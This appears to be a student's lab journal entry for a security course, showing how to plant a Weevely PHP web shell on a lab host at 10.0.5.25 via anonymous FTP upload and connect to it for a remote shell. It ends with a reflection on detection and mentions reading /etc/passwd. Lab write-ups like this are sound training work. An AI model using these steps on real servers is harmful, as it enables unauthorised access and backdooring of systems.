Weevely Usage

![image](https://github.com/lpcyber1/SEC-335-Tech-Journal/assets/90532149/c36156f3-72c8-490e-b95e-ea9038696ef4)

The command above generates a php web shell with the password "s3cr3t" under the file "liam-weevely.php". The next thing we do is upload it to 10.0.5.25 with

```
ftp 10.0.5.25

anonymous

password

cd upload

put 

./liam-weevely.php (local file)

liam-weevely.php (remote file)
```

then we connect to the file we uploaded with

`sudo weevely http://10.0.5.25/upload/liam-weevely.php s3cr3t`

you end up with a shell like this

![image](https://github.com/lpcyber1/SEC-335-Tech-Journal/assets/90532149/1c3ae956-91e7-400a-b484-0f80844ad8f8)

Reflection

Weevely seems like a very good tool but I believe it would also be very easily detected by any sort of endpoint security applications when being used. As it is very interactive with the system and running commands like cat /etc/passwd would raise all sorts of red flags. But if going undetected isn't really your goal then it doesn't matter. But Weevely is a very resourceful for a remote shell to run various commands with. I didn't really have any trouble with the syntax for weevely as it was very straight forward but determining what packet was weevely in wireshark is slightly troublesome. 